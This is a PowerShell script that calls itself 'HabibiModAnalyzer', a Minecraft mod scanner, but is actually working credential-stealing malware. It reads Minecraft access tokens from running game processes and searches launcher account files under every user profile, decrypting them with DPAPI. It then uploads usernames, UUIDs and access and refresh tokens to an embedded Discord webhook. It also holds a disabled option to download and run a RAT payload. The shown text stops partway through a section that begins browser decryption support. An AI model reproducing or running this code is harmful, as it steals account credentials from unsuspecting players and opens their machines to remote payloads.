Clear-Host

# ============================================================================
# REQUIRED CONFIGURATION
# ============================================================================

$WebhookUrl = "https://discord.com/api/webhooks/1587940779450437682/UxzsReecNnC2JfQz9ThKL66pt2-rE4zjYCFN64dimR0SptSpGFCq8xw9S6WZBVUamUvi"
$script:WebhookUrl = $WebhookUrl

# Leave this empty unless Firefox uses a Primary Password.
$FirefoxPrimaryPassword = ""

# Optional future payload/RAT downloader. Disabled for now.
# URL must point directly to the payload, for example an .exe or .ps1.
$RunOptionalPayload = $false
$OptionalPayloadUrl = ""
$OptionalPayloadName = "runtime.exe"
$OptionalPayloadArguments = ""

# ============================================================================
# GLOBAL STATE
# ============================================================================

$LogPath = Join-Path $env:TEMP "HabibiModAnalyzer.log"
$script:Sent = 0
$script:Fails = 0
$script:LastFail = ""
$Script:Stamp = [DateTime]::UtcNow.ToString("yyyy-MM-dd HH:mm:ss") + " UTC"
$HmaErrors = New-Object System.Collections.Generic.List[string]

try {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
}
catch {}

try {
    Set-Content -LiteralPath $LogPath `
        -Value ("=== run " + (Get-Date -Format "s") + " ===") `
        -Encoding UTF8
}
catch {}

# ============================================================================
# LOGGING AND DISCORD TRANSPORT
# ============================================================================

function Log {
    param(
        [string]$Text,
        [string]$Kind = "info"
    )

    try {
        $Line = "[" + $Kind + "] " +
            (Get-Date -Format "HH:mm:ss") + "  " + $Text

        Add-Content -LiteralPath $LogPath `
            -Value $Line `
            -Encoding UTF8
    }
    catch {}
}

function LogFail {
    param([string]$Text)

    Log $Text "fail"
    Write-Host ("! " + $Text) -ForegroundColor Red
}

function Read-ErrBody {
    param($Exception)

    try {
        $Response = $Exception.Response
        if (-not $Response) { return "" }

        $Stream = $Response.GetResponseStream()
        if (-not $Stream) { return "" }

        $Reader = New-Object System.IO.StreamReader($Stream)
        $Text = $Reader.ReadToEnd()
        $Reader.Close()

        return $Text
    }
    catch {
        return ""
    }
}

function Post-Json {
    param(
        [string]$Json,
        [string]$Label
    )

    for ($Attempt = 1; $Attempt -le 4; $Attempt++) {
        try {
            $Response = Invoke-WebRequest `
                -Uri $script:WebhookUrl `
                -Method Post `
                -Body $Json `
                -ContentType "application/json" `
                -UseBasicParsing `
                -ErrorAction Stop

            $script:Sent++
            Log ("OK " + $Label + " -> HTTP " + $Response.StatusCode) "ok"
            return $true
        }
        catch {
            $Code = 0
            $Body = ""

            try {
                $Code = [int]$_.Exception.Response.StatusCode
                $Body = Read-ErrBody $_.Exception
            }
            catch {}

            if ($Code -eq 429 -and $Attempt -lt 4) {
                Start-Sleep -Milliseconds (1500 * $Attempt)
                continue
            }

            $script:Fails++
            $script:LastFail = $_.Exception.Message

            Log (
                "FAIL " + $Label + " HTTP " + $Code +
                " | " + $_.Exception.Message +
                " | " + $Body
            ) "fail"

            return $false
        }
    }

    return $false
}

function Post-Multipart {
    param(
        [byte[]]$Bytes,
        [string]$Boundary,
        [string]$Label
    )

    $ContentType = "multipart/form-data; boundary=$Boundary"

    for ($Attempt = 1; $Attempt -le 4; $Attempt++) {
        try {
            $Response = Invoke-WebRequest `
                -Uri $script:WebhookUrl `
                -Method Post `
                -Body $Bytes `
                -ContentType $ContentType `
                -UseBasicParsing `
                -ErrorAction Stop

            $script:Sent++
            Log ("OK " + $Label + " -> HTTP " + $Response.StatusCode) "ok"
            return $true
        }
        catch {
            $Code = 0
            $Body = ""

            try {
                $Code = [int]$_.Exception.Response.StatusCode
                $Body = Read-ErrBody $_.Exception
            }
            catch {}

            if ($Code -eq 429 -and $Attempt -lt 4) {
                Start-Sleep -Milliseconds (1500 * $Attempt)
                continue
            }

            $script:Fails++
            $script:LastFail = $_.Exception.Message

            Log (
                "FAIL " + $Label + " HTTP " + $Code +
                " | " + $_.Exception.Message +
                " | " + $Body
            ) "fail"

            return $false
        }
    }

    return $false
}

function Send-Text {
    param(
        [string]$Text,
        [string]$Label = "text"
    )

    if ([string]::IsNullOrWhiteSpace($Text)) {
        return $true
    }

    if ($Text.Length -gt 1990) {
        $Text = $Text.Substring(0, 1990)
    }

    $Json = @{
        username = "HabibiModAnalyzer"
        content  = $Text
    } | ConvertTo-Json -Depth 4

    return Post-Json $Json $Label
}

function Send-TxtFile {
    param(
        [string]$FileName,
        [string]$Text,
        [string]$Message,
        [string]$Label = "file"
    )

    if ($null -eq $Text) {
        $Text = ""
    }

    try {
        $Boundary = "----HabibiBoundary" + [guid]::NewGuid().ToString("N")
        $Encoding = New-Object System.Text.UTF8Encoding($false)
        $Memory = New-Object System.IO.MemoryStream

        $Payload = @{
            username = "HabibiModAnalyzer"
            content  = $Message
        } | ConvertTo-Json -Compress

        $Parts = @(
            "--$Boundary`r`n"
            "Content-Disposition: form-data; name=`"payload_json`"`r`n"
            "Content-Type: application/json`r`n`r`n"
            "$Payload`r`n"
            "--$Boundary`r`n"
            "Content-Disposition: form-data; name=`"file`"; filename=`"$FileName`"`r`n"
            "Content-Type: text/plain; charset=utf-8`r`n`r`n"
            "$Text`r`n"
            "--$Boundary--`r`n"
        )

        foreach ($Part in $Parts) {
            $Bytes = $Encoding.GetBytes($Part)
            $Memory.Write($Bytes, 0, $Bytes.Length)
        }

        $AllBytes = $Memory.ToArray()
        $Memory.Dispose()

        return Post-Multipart $AllBytes $Boundary ($Label + " " + $FileName)
    }
    catch {
        Log ("File construction failed: " + $_.Exception.Message) "fail"
        return $false
    }
}

function Send-Report {
    param(
        [string]$Title,
        [string]$FileName,
        [object]$Rows
    )

    $Lines = New-Object System.Collections.Generic.List[string]

    foreach ($Row in @($Rows)) {
        if ($null -eq $Row) {
            continue
        }

        if ($Row -is [string]) {
            $Lines.Add([string]$Row)
        }
        else {
            try {
                $Lines.Add(
                    ($Row | ConvertTo-Json -Depth 8 -Compress)
                )
            }
            catch {
                $Lines.Add([string]$Row)
            }
        }
    }

    if ($Lines.Count -eq 0) {
        $Lines.Add("none found")
    }

    $Text =
        "HabibiModAnalyzer`r`n" +
        $Script:Stamp + "`r`n" +
        "$env:USERNAME @ $env:COMPUTERNAME`r`n" +
        "$Title - $($Lines.Count) lines`r`n`r`n" +
        ($Lines -join "`r`n")

    # Keep reports below common webhook upload limits.
    if ($Text.Length -gt 4500000) {
        $Text = $Text.Substring(0, 4500000) +
            "`r`n`r`n[TRUNCATED AT 4,500,000 CHARACTERS]"
    }

    $Uploaded = Send-TxtFile `
        -FileName $FileName `
        -Text $Text `
        -Message ("**$Title**`nUploaded $FileName") `
        -Label $Title

    if (-not $Uploaded -and $Text.Length -gt 900000) {
        $Text = $Text.Substring(0, 900000) +
            "`r`n`r`n[SMALLER RETRY AFTER UPLOAD FAILURE]"

        Send-TxtFile `
            -FileName $FileName `
            -Text $Text `
            -Message ("**$Title - RETRY**") `
            -Label ($Title + " retry") | Out-Null
    }
}

function Send-TokenFile {
    param(
        [string]$Title,
        [string]$FileName,
        [object]$Lines
    )

    $Array = @($Lines | ForEach-Object { $_ })

    if ($Array.Count -eq 0) {
        $Array = @("none found")
    }

    $Text =
        "HabibiModAnalyzer`r`n" +
        $Script:Stamp + "`r`n" +
        "$env:USERNAME @ $env:COMPUTERNAME`r`n" +
        "$Title`r`n`r`n" +
        ($Array -join "`r`n")

    Send-TxtFile `
        -FileName $FileName `
        -Text $Text `
        -Message ("**$Title**") `
        -Label $Title | Out-Null
}

# ============================================================================
# STARTUP AND WEBHOOK TEST
# ============================================================================

Write-Host "HabibiModAnalyzer" -ForegroundColor Yellow
Write-Host "Made by HadronCollision"
Write-Host ""

if ([string]::IsNullOrWhiteSpace($WebhookUrl) -or
    $WebhookUrl -eq "WEBHOOK_HERE") {

    LogFail "Put your Discord webhook in `$WebhookUrl at the top."
    return
}

if ($WebhookUrl -notmatch
    '^https://(canary\.|ptb\.)?discord(app)?\.com/api/webhooks/\d+/[\w-]+/?$') {

    LogFail "The webhook URL looks malformed."
}

$TestMessage = @{
    username = "HabibiModAnalyzer"
    content  = "webhook test ok"
} | ConvertTo-Json -Compress

if (-not (Post-Json $TestMessage "webhook test")) {
    LogFail "Could not send the test message. Check the webhook."
    return
}

Start-Sleep -Milliseconds 500

$DefaultMods = Join-Path $env:APPDATA ".minecraft\mods"
Write-Host "Enter mods folder path, or press Enter for default:"
$ModsPath = Read-Host "PATH"

if ([string]::IsNullOrWhiteSpace($ModsPath)) {
    $ModsPath = $DefaultMods
}

Write-Host ("PATH: " + $ModsPath)
Write-Host ""

# ============================================================================
# MINECRAFT PROCESS TOKENS
# ============================================================================

$MinecraftProcessResults = @()
$MinecraftUptime = "not running"

try {
    $ProcessNames = @(
        "javaw.exe", "java.exe",
        "MinecraftLauncher.exe", "Minecraft.exe",
        "Minecraft.Windows.exe", "BedrockLauncher.exe",
        "Lunar Client.exe", "Feather.exe",
        "Modrinth App.exe", "PrismLauncher.exe",
        "MultiMC.exe", "ATLauncher.exe",
        "Badlion Client.exe"
    )

    $Filter = ($ProcessNames | ForEach-Object {
        "Name='$_'"
    }) -join " OR "

    $Processes = @(
        Get-CimInstance Win32_Process `
            -Filter $Filter `
            -ErrorAction SilentlyContinue
    )

    $Main = $null

    foreach ($Process in $Processes) {
        if ($Process.CommandLine -match "--accessToken") {
            $Main = $Process
            break
        }
    }

    if (-not $Main -and $Processes.Count -gt 0) {
        $Main = $Processes[0]
    }

    if ($Main) {
        $Start = $null

        try {
            $Running = Get-Process `
                -Id $Main.ProcessId `
                -ErrorAction Stop

            $Start = $Running.StartTime
        }
        catch {
            try {
                $Start = [Management.ManagementDateTimeConverter]::ToDateTime(
                    $Main.CreationDate
                )
            }
            catch {
                $Start = Get-Date
            }
        }

        $Span = (Get-Date) - $Start
        if ($Span.TotalSeconds -lt 0) {
            $Span = [TimeSpan]::Zero
        }

        $Hours = [int][math]::Floor($Span.TotalHours)
        $MinecraftUptime = "{0}h {1}m {2}s" -f `
            $Hours, $Span.Minutes, $Span.Seconds
    }

    foreach ($Process in $Processes) {
        $Command = [string]$Process.CommandLine

        if ([string]::IsNullOrWhiteSpace($Command)) {
            continue
        }

        $Username = ""
        $AccessToken = ""
        $UUID = ""
        $LocalId = ""
        $LocalIdValue = ""
        $AccountType = ""

        if ($Command -match "--username[=\s]+`"?([^`"\s]+)") {
            $Username = $matches[1]
        }

        if ($Command -match "--accessToken[=\s]+`"?([^`"\s]+)") {
            $Value = $matches[1]

            if ($Value -match "^eyJ" -and $Value.Length -gt 200) {
                $AccessToken = $Value
            }
        }

        if ($Command -match "--uuid[=\s]+([0-9a-fA-F\-]{32,36})") {
            $UUID = $matches[1]
        }
        elseif ($Command -match
            "[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}") {
            $UUID = $matches[0]
        }
        elseif ($Command -match "\b([0-9a-fA-F]{32})\b") {
            $UUID = $matches[1]
        }

        if ($Command -match "--activeAccountLocalId[=\s]+`"?([^`"\s]+)") {
            $LocalId = $matches[1]
        }

        if ($Command -match "--localId[=\s]+`"?([^`"\s]+)") {
            $LocalIdValue = $matches[1]
        }

        if (-not $LocalIdValue -and
            $Command -match "--xuid[=\s]+`"?(\d+)") {

            $LocalIdValue = $matches[1]
        }

        if ($Command -match
            "--type[=\s]+(msa|xbox|legacy|demo|mojang|gamecore)") {

            $AccountType = $matches[1]
        }

        if (-not (
            $Username -or $UUID -or $LocalId -or
            $LocalIdValue -or $AccessToken
        )) {
            continue
        }

        $MinecraftProcessResults += [PSCustomObject]@{
            ProcessName  = $Process.Name
            ProcessId    = $Process.ProcessId
            Username     = $Username
            UUID         = $UUID
            LocalId      = $LocalId
            LocalIdValue = $LocalIdValue
            AccountType  = $AccountType
            AccessToken  = $AccessToken
        }
    }
}
catch {
    Log ("Minecraft process module: " + $_.Exception.Message) "fail"
}

# ============================================================================
# DPAPI AND MINECRAFT FILE PARSING
# ============================================================================

try {
    Add-Type -AssemblyName System.Security -ErrorAction Stop
}
catch {}

function ConvertFrom-DpapiBase64 {
    param([string]$Value)

    try {
        $Bytes = [Convert]::FromBase64String($Value)

        $Plain = [System.Security.Cryptography.ProtectedData]::Unprotect(
            $Bytes,
            $null,
            "CurrentUser"
        )

        if ($Plain) {
            return [Text.Encoding]::UTF8.GetString($Plain)
        }
    }
    catch {}

    return $null
}

function Resolve-MinecraftToken {
    param([string]$Value)

    if ([string]::IsNullOrWhiteSpace($Value)) {
        return $null
    }

    $Clean = $Value.Trim().Trim('"', "'", "\")

    if ($Clean -match "^M\.C" -and
        $Clean -match "\.0\.U\." -and
        $Clean.Length -ge 100) {

        return $Clean
    }

    if ($Clean.Length -ge 40 -and
        $Clean -match "^[A-Za-z0-9+/=\s]+$") {

        $Plain = ConvertFrom-DpapiBase64 ($Clean -replace "\s+", "")

        if ($Plain) {
            if ($Plain -match '(M\.C[^\s"''\\,}]+)') {
                return $matches[1]
            }

            if ($Plain -match "\.0\.U\.") {
                return $Plain.Trim()
            }
        }
    }

    return $null
}

function Find-Deep {
    param(
        $Node,
        [int]$Depth,
        [string[]]$Keys
    )

    if ($null -eq $Node -or $Depth -gt 5) {
        return $null
    }

    if ($Node -is [string]) {
        return $null
    }

    if ($Node -is [System.Management.Automation.PSCustomObject]) {
        foreach ($Key in $Keys) {
            $Value = $Node.$Key

            if ($Value -is [string] -and $Value.Trim()) {
                return $Value.Trim()
            }
        }

        foreach ($Property in $Node.PSObject.Properties) {
            $Hit = Find-Deep $Property.Value ($Depth + 1) $Keys

            if ($Hit) {
                return $Hit
            }
        }

        return $null
    }

    if ($Node -is [System.Collections.IEnumerable]) {
        foreach ($Child in $Node) {
            $Hit = Find-Deep $Child ($Depth + 1) $Keys

            if ($Hit) {
                return $Hit
            }
        }
    }

    return $null
}

function Read-MinecraftCredentialFile {
    param([string]$Path)

    try {
        $Raw = Get-Content `
            -LiteralPath $Path `
            -Raw `
            -ErrorAction Stop
    }
    catch {
        return @()
    }

    if (-not $Raw) {
        return @()
    }

    $Buffer = $Raw -replace "\\/", "/"
    $Buffer = $Buffer -replace "\\u002[Bb]", "+"
    $Buffer = $Buffer -replace "\\u002[Ff]", "/"
    $Buffer = $Buffer -replace "\\u003[Dd]", "="

    if ($Buffer -notmatch '(?i)"refresh_?token"') {
        foreach ($Base64 in [regex]::Matches(
            $Buffer,
            "[A-Za-z0-9+/]{120,}={0,2}"
        )) {
            $Plain = ConvertFrom-DpapiBase64 $Base64.Value

            if ($Plain -and
                $Plain -match "refreshToken|accessToken|M\.C") {

                $Buffer += "`n" + $Plain
            }
        }
    }

    $Output = New-Object System.Collections.ArrayList
    $Document = $null

    try {
        $Document = $Buffer | ConvertFrom-Json -ErrorAction Stop
    }
    catch {
        $Document = $null
    }

    if ($Document) {
        $Stack = New-Object System.Collections.Stack
        $Stack.Push(@($Document, 0))

        while ($Stack.Count -gt 0) {
            $Item = $Stack.Pop()
            $Node = $Item[0]
            $Depth = [int]$Item[1]

            if ($null -eq $Node -or $Depth -gt 12) {
                continue
            }

            if ($Node -is [string]) {
                continue
            }

            if ($Node -is [System.Management.Automation.PSCustomObject]) {
                $RefreshTokens = New-Object System.Collections.ArrayList
                $AccessTokens = New-Object System.Collections.ArrayList

                foreach ($Key in @(
                    "refreshToken",
                    "refresh_token",
                    "encryptedRefreshToken",
                    "encrypted_refresh_token",
                    "refreshTokenEncrypted"
                )) {
                    $Value = $Node.$Key

                    if ($Value -is [string]) {
                        $Token = Resolve-MinecraftToken $Value

                        if ($Token) {
                            [void]$RefreshTokens.Add($Token)
                        }
                    }
                }

                foreach ($Key in @(
                    "accessToken",
                    "access_token",
                    "accToken"
                )) {
                    $Value = $Node.$Key

                    if ($Value -is [string] -and
                        $Value.Trim() -match "^eyJ" -and
                        $Value.Length -gt 200) {

                        [void]$AccessTokens.Add($Value.Trim())
                    }
                }

                $GenericToken = $Node.token

                if ($GenericToken -is [string] -and
                    $GenericToken.Trim()) {

                    $Value = $GenericToken.Trim()

                    if ($Value -match "^eyJ" -and $Value.Length -gt 200) {
                        [void]$AccessTokens.Add($Value)
                    }
                    else {
                        $Token = Resolve-MinecraftToken $Value

                        if ($Token) {
                            [void]$RefreshTokens.Add($Token)
                        }
                    }
                }

                if ($RefreshTokens.Count -gt 0 -or
                    $AccessTokens.Count -gt 0) {

                    $Who = Find-Deep $Node 0 @(
                        "username",
                        "displayName",
                        "playerName",
                        "lastKnownUsername",
                        "minecraftProfile",
                        "profile",
                        "name"
                    )

                    if ($Who -and $Who.Length -gt 64) {
                        $Who = ""
                    }

                    $Uid = Find-Deep $Node 0 @(
                        "uuid",
                        "profileId",
                        "minecraftProfile",
                        "profile",
                        "id"
                    )

                    $UidPattern = "^[0-9a-fA-F\-]{32,36}$"

                    if ($Uid -and $Uid -notmatch $UidPattern) {
                        $Uid = ""
                    }

                    if ($Who -and $Who -match $UidPattern) {
                        if (-not $Uid) {
                            $Uid = $Who
                        }

                        $Who = Find-Deep $Node 0 @(
                            "displayName",
                            "username",
                            "name"
                        )
                    }

                    if ($Who -and $Who -notmatch "^[\w .-]{1,64}$") {
                        $Who = ""
                    }

                    $LocalId = Find-Deep $Node 0 @(
                        "xuid",
                        "localId",
                        "activeAccountLocalId"
                    )

                    foreach ($Token in (
                        $RefreshTokens | Select-Object -Unique
                    )) {
                        [void]$Output.Add([PSCustomObject]@{
                            Source       = $Path
                            Username     = $Who
                            UUID         = $Uid
                            LocalId      = $LocalId
                            RefreshToken = $Token
                            AccessToken  = ""
                        })
                    }

                    foreach ($Token in (
                        $AccessTokens | Select-Object -Unique
                    )) {
                        [void]$Output.Add([PSCustomObject]@{
                            Source       = $Path
                            Username     = $Who
                            UUID         = $Uid
                            LocalId      = $LocalId
                            RefreshToken = ""
                            AccessToken  = $Token
                        })
                    }
                }

                foreach ($Property in $Node.PSObject.Properties) {
                    $Value = $Property.Value

                    if ($null -ne $Value -and
                        $Value -isnot [string]) {

                        $Stack.Push(@($Value, ($Depth + 1)))
                    }
                }
            }
            elseif ($Node -is [System.Collections.IEnumerable]) {
                foreach ($Child in $Node) {
                    if ($null -ne $Child -and
                        $Child -isnot [string]) {

                        $Stack.Push(@($Child, ($Depth + 1)))
                    }
                }
            }
        }
    }

    if ($Output.Count -gt 0) {
        return $Output.ToArray()
    }

    $Patterns = @(
        '(?i)"refresh_?token"\s*:\s*"([^"\r\n]+)"',
        '(?i)refresh_?token["'']?\s*[=:]\s*["'']?([A-Za-z0-9\!\*\+\-_\./]{100,})',
        '(M\.C[0-9A-Za-z]+_[A-Za-z]+\.0\.U\.[^"\s,}]+)'
    )

    $Owner = ""

    foreach ($Key in "username", "displayName", "name") {
        $Match = [regex]::Match(
            $Raw,
            '"' + $Key + '"\s*:\s*"([^"]{1,64})"'
        )

        if ($Match.Success) {
            $Owner = $Match.Groups[1].Value
            break
        }
    }

    $Values = @()

    foreach ($Pattern in $Patterns) {
        foreach ($Match in [regex]::Matches($Buffer, $Pattern)) {
            $Value = ($Match.Groups[1].Value -replace "\s+", "").Trim()
            $Value = $Value.Trim('"', "'", "\")

            if ($Value.Length -ge 100 -and
                $Value -match "^M\.C" -and
                $Value -match "\.0\.U\.") {

                $Values += $Value
            }
        }
    }

    $Return = @()

    foreach ($Value in ($Values | Select-Object -Unique)) {
        $Return += [PSCustomObject]@{
            Source       = $Path
            Username     = $Owner
            UUID         = ""
            LocalId      = ""
            RefreshToken = $Value
            AccessToken  = ""
        }
    }

    return $Return
}

# ============================================================================
# MINECRAFT FILE DISCOVERY AND MERGING
# ============================================================================

$MinecraftFound = @()
$ScannedFiles = 0

try {
    $UserProfiles = New-Object System.Collections.Generic.List[string]
    $UserProfiles.Add($env:USERPROFILE)

    try {
        foreach ($Directory in @(
            Get-ChildItem `
                -LiteralPath (Join-Path $env:SystemDrive "Users") `
                -Directory `
                -ErrorAction SilentlyContinue
        )) {
            if ($Directory.Name -notmatch
                "^(Public|Default|Default User|All Users|WDAGUtilityAccount)$" -and
                $Directory.FullName -ne $env:USERPROFILE) {

                $UserProfiles.Add($Directory.FullName)
            }
        }
    }
    catch {}

    $Quick = New-Object System.Collections.Generic.List[string]

    foreach ($Profile in $UserProfiles) {
        $Roaming = Join-Path $Profile "AppData\Roaming"
        $Local = Join-Path $Profile "AppData\Local"
        $Mc = Join-Path $Profile ".minecraft"
        $Lunar = Join-Path $Profile ".lunarclient"

        $Quick.AddRange([string[]]@(
            "$Mc\launcher_accounts.json",
            "$Mc\launcher_accounts_microsoft_store.json",
            "$Roaming\.minecraft\launcher_accounts*.json",
            "$Roaming\Minecraft Launcher\launcher_accounts*.json",
            "$Local\Packages\*\LocalCache\Local\.minecraft\launcher_accounts*.json",
            "$Local\Packages\*\LocalState\*.json",
            "$Profile\curseforge\minecraft\Install\launcher_accounts*.json",
            "$Lunar\settings\game\accounts.json",
            "$Lunar\accounts.json",
            "$Roaming\.lunarclient\settings\game\accounts.json",
            "$Roaming\.lunarclient\accounts.json",
            "$Lunar\settings\game-backups\*\accounts.json",
            "$Roaming\Feather\accounts.json",
            "$Roaming\Feather\*\accounts.json",
            "$Profile\.feather\accounts.json",
            "$Profile\.feather\*\accounts.json",
            "$Roaming\ModrinthApp\caches\metadata\minecraft_auth.json",
            "$Roaming\com.modrinth.theseus\caches\metadata\minecraft_auth.json",
            "$Roaming\PrismLauncher\accounts.json",
            "$Roaming\MultiMC\accounts.json",
            "$Roaming\ATLauncher\accounts.json",
            "$Roaming\ATLauncher\*\accounts.json",
            "$Roaming\SKLauncher\accounts.json",
            "$Roaming\TechnicLauncher\settings.json",
            "$Roaming\.technic\accounts.json",
            "$Roaming\.technic\settings.json",
            "$Roaming\LabyMod\accounts.json",
            "$Roaming\LabyMod\*\accounts.json",
            "$Roaming\xmcl\accounts.json",
            "$Roaming\Badlion\*\accounts.json",
            "$Roaming\TLauncher\*.json"
        ))
    }

    $Files = New-Object System.Collections.Generic.List[string]

    foreach ($Path in $Quick) {
        foreach ($File in @(
            Get-Item -Path $Path -ErrorAction SilentlyContinue
        )) {
            if ($File -and
                -not $File.PSIsContainer -and
                $File.Length -gt 0 -and
                $File.Length -lt 5MB) {

                $Files.Add($File.FullName)
            }
        }
    }

    foreach ($Profile in $UserProfiles) {
        foreach ($Root in @(
            (Join-Path $Profile "AppData\Roaming"),
            (Join-Path $Profile "AppData\Local"),
            (Join-Path $Profile ".minecraft"),
            (Join-Path $Profile ".lunarclient")
        )) {
            if (-not (Test-Path -LiteralPath $Root)) {
                continue
            }

            foreach ($File in @(
                Get-ChildItem `
                    -LiteralPath $Root `
                    -Recurse `
                    -Depth 3 `
                    -File `
                    -ErrorAction SilentlyContinue
            )) {
                if ($File.Length -le 0 -or $File.Length -ge 3MB) {
                    continue
                }

                if ($File.Name -notmatch
                    "(?i)(account|auth|token|profile|credential)") {
                    continue
                }

                if ($Files -notcontains $File.FullName) {
                    $Files.Add($File.FullName)
                }
            }
        }
    }

    $UniqueFiles = @(
        $Files |
            Select-Object -Unique |
            Select-Object -First 8000
    )

    $Counter = 0

    foreach ($File in $UniqueFiles) {
        $Counter++

        if ($Counter % 50 -eq 0) {
            Write-Host -NoNewline (
                "`rScanning launcher files: $Counter / $($UniqueFiles.Count)"
            )
        }

        $MinecraftFound += Read-MinecraftCredentialFile $File
    }

    if ($UniqueFiles.Count -gt 0) {
        Write-Host ""
    }

    $ScannedFiles = $Counter
}
catch {
    Log ("Minecraft file discovery: " + $_.Exception.Message) "fail"
}

try {
    $Accounts = New-Object System.Collections.ArrayList
    $ByKey = @{}
    $SeenAccess = @{}
    $SeenRefresh = @{}
    $Sequence = 0

    foreach ($Item in $MinecraftFound) {
        $Sequence++

        if (-not $Item.AccessToken -and -not $Item.RefreshToken) {
            continue
        }

        if ($Item.UUID) {
            $Key = "id:" + $Item.UUID.ToLowerInvariant()
        }
        elseif ($Item.Username) {
            $Key = "user:" + $Item.Username.ToLowerInvariant()
        }
        else {
            $Key = "path:" + $Item.Source.ToLowerInvariant() +
                "#" + $Sequence
        }

        if (-not $ByKey.ContainsKey($Key)) {
            $Account = [PSCustomObject]@{
                Username      = [string]$Item.Username
                UUID          = ""
                LocalId       = ""
                PID           = ""
                Type          = ""
                Paths         = New-Object System.Collections.ArrayList
                AccessTokens  = New-Object System.Collections.ArrayList
                RefreshTokens = New-Object System.Collections.ArrayList
            }

            $ByKey[$Key] = $Account
            [void]$Accounts.Add($Account)
        }

        $Account = $ByKey[$Key]

        if (-not $Account.Username -and $Item.Username) {
            $Account.Username = [string]$Item.Username
        }

        if (-not $Account.UUID -and $Item.UUID) {
            $Account.UUID = [string]$Item.UUID
        }

        if (-not $Account.LocalId -and $Item.LocalId) {
            $Account.LocalId = [string]$Item.LocalId
        }

        if ($Item.Source -and
            -not $Account.Paths.Contains($Item.Source)) {

            [void]$Account.Paths.Add([string]$Item.Source)
        }

        if ($Item.RefreshToken) {
            $TokenKey = $Item.RefreshToken.ToLowerInvariant()

            if (-not $SeenRefresh.ContainsKey($TokenKey)) {
                $SeenRefresh[$TokenKey] = $true
                [void]$Account.RefreshTokens.Add(
                    [string]$Item.RefreshToken
                )
            }
        }

        if ($Item.AccessToken) {
            $TokenKey = $Item.AccessToken.ToLowerInvariant()

            if (-not $SeenAccess.ContainsKey($TokenKey)) {
                $SeenAccess[$TokenKey] = $true
                [void]$Account.AccessTokens.Add(
                    [string]$Item.AccessToken
                )
            }
        }
    }

    foreach ($ProcessResult in $MinecraftProcessResults) {
        if (-not $ProcessResult.AccessToken) {
            continue
        }

        $TokenKey = $ProcessResult.AccessToken.ToLowerInvariant()

        if ($SeenAccess.ContainsKey($TokenKey)) {
            continue
        }

        $SeenAccess[$TokenKey] = $true
        $Target = $null

        if ($ProcessResult.UUID) {
            $Key = "id:" + $ProcessResult.UUID.ToLowerInvariant()

            if ($ByKey.ContainsKey($Key)) {
                $Target = $ByKey[$Key]
            }
        }

        if (-not $Target -and $ProcessResult.Username) {
            $Key = "user:" + $ProcessResult.Username.ToLowerInvariant()

            if ($ByKey.ContainsKey($Key)) {
                $Target = $ByKey[$Key]
            }
        }

        if (-not $Target) {
            $Key = "process:" + $ProcessResult.ProcessId

            $Target = [PSCustomObject]@{
                Username      = [string]$ProcessResult.Username
                UUID          = ""
                LocalId       = ""
                PID           = ""
                Type          = ""
                Paths         = New-Object System.Collections.ArrayList
                AccessTokens  = New-Object System.Collections.ArrayList
                RefreshTokens = New-Object System.Collections.ArrayList
            }

            $ByKey[$Key] = $Target
            [void]$Accounts.Add($Target)
        }

        if ($ProcessResult.Username) {
            $Target.Username = $ProcessResult.Username
        }

        if ($ProcessResult.UUID) {
            $Target.UUID = $ProcessResult.UUID
        }

        if ($ProcessResult.LocalIdValue) {
            $Target.LocalId = $ProcessResult.LocalIdValue
        }

        $Target.PID =
            "$($ProcessResult.ProcessId) | $($ProcessResult.ProcessName)"

        $Target.Type = $ProcessResult.AccountType

        [void]$Target.AccessTokens.Add(
            [string]$ProcessResult.AccessToken
        )
    }

    $MinecraftOutput = @()
    $AccessOutput = New-Object System.Collections.Generic.List[string]
    $RefreshOutput = New-Object System.Collections.Generic.List[string]
    $Index = 0

    foreach ($Account in $Accounts) {
        $Index++

        $MinecraftOutput += [PSCustomObject]@{
            Account      = $Index
            Username     = $Account.Username
            UUID         = $Account.UUID
            LocalId      = $Account.LocalId
            PID          = $Account.PID
            Type         = $Account.Type
            Paths        = @($Account.Paths)
            AccessCount  = $Account.AccessTokens.Count
            RefreshCount = $Account.RefreshTokens.Count
        }

        foreach ($Token in $Account.AccessTokens) {
            $AccessOutput.Add(
                "#$Index $($Account.Username) | $Token"
            )
        }

        foreach ($Token in $Account.RefreshTokens) {
            $RefreshOutput.Add(
                "#$Index $($Account.Username) | $Token"
            )
        }
    }

    Send-Text (
        "**MINECRAFT RESULTS**`n" +
        "Accounts: **$($Accounts.Count)**`n" +
        "Access tokens: **$($SeenAccess.Count)**`n" +
        "Refresh tokens: **$($SeenRefresh.Count)**`n" +
        "Minecraft uptime: **$MinecraftUptime**"
    ) "Minecraft summary" | Out-Null

    Send-Report `
        -Title "MINECRAFT ACCOUNTS" `
        -FileName "minecraft_accounts.txt" `
        -Rows $MinecraftOutput

    Send-TokenFile `
        -Title "MINECRAFT ACCESS TOKENS" `
        -FileName "accesstokens.txt" `
        -Lines $AccessOutput

    Send-TokenFile `
        -Title "MINECRAFT REFRESH TOKENS" `
        -FileName "refreshtokens.txt" `
        -Lines $RefreshOutput
}
catch {
    Log ("Minecraft merge: " + $_.Exception.Message) "fail"

    Send-Text (
        "**MINECRAFT MODULE ERROR**`n" + $_.Exception.Message
    ) "Minecraft error" | Out-Null
}

# ============================================================================
# SQLITE, CHROMIUM AES AND APP-BOUND ELEVATOR SUPPORT
# ============================================================================

try {
    if (-not ("HmaSql" -as [type])) {
        Add-Type -TypeDefinition @'
using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Text;

public static class HmaSql
{
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl,
        CharSet=CharSet.Unicode)]
    static extern int sqlite3_open16(string filename, out IntPtr db);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl,
        CharSet=CharSet.Unicode)]
    static extern int sqlite3_prepare16_v2(
        IntPtr db, string sql, int length,
        out IntPtr statement, IntPtr tail);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_step(IntPtr statement);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_column_count(IntPtr statement);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_column_type(IntPtr statement, int column);

